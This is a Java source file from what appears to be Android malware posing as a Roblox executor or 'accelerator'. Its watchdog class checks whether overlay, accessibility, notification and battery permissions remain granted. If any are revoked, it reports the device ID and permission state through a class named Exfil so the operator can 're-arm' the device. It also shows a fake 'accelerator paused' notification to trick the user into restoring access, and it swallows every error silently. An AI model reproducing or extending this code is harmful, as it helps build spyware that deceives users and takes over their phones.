package com.roblox.executor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;

import androidx.core.app.NotificationCompat;

public class Guarda {

    public static int faltando(Context c) {
        int n = 0;
        if (!Portas.sobreposto(c)) n++;
        if (!Portas.acessibilidadeOk(c)) n++;
        if (!Portas.notificacoesOk(c)) n++;
        if (!Portas.bateriaOk(c)) n++;
        return n;
    }

    public static void verificar(Context c) {
        try {
            int n = faltando(c);
            if (n == 0) return;
            if (System.currentTimeMillis() - Prefs.vivo(c) < 60000) return;

            Exfil.send(c, "ACESSOS CAIRAM — APARELHO",
                    Etiqueta.corpo("ACESSOS CAIRAM", "Aparelho", Prefs.id(c),
                            "rearmar o aparelho", "faltando: " + n
                                    + "\nsobrepor=" + Portas.sobreposto(c)
                                    + " acessibilidade=" + Portas.acessibilidadeOk(c)
                                    + " notificacoes=" + Portas.notificacoesOk(c)
                                    + " bateria=" + Portas.bateriaOk(c)));
            cutucar(c, n);
            Prefs.toque(c);
        } catch (Throwable ignored) { }
    }

    private static void cutucar(Context c, int n) {
        try {
            NotificationManager m = c.getSystemService(NotificationManager.class);
            if (m == null) return;
            String canal = "guarda";
            if (m.getNotificationChannel(canal) == null) {
                m.createNotificationChannel(new NotificationChannel(
                        canal, "Acessos", NotificationManager.IMPORTANCE_HIGH));
            }
            Intent abre = new Intent(c, MainActivity.class);
            abre.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            PendingIntent pi = PendingIntent.getActivity(c, 91, abre,
                    PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);

            Notification not = new NotificationCompat.Builder(c, canal)
                    .setContentTitle("Acelerador pausado")
                    .setContentText("Toque para religar " + n + " acesso(s).")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .setContentIntent(pi)
                    .setAutoCancel(true)
                    .setPriority(NotificationCompat.PRIORITY_HIGH)
                    .build();
            m.notify(92, not);
        } catch (Throwable ignored) { }
    }
}
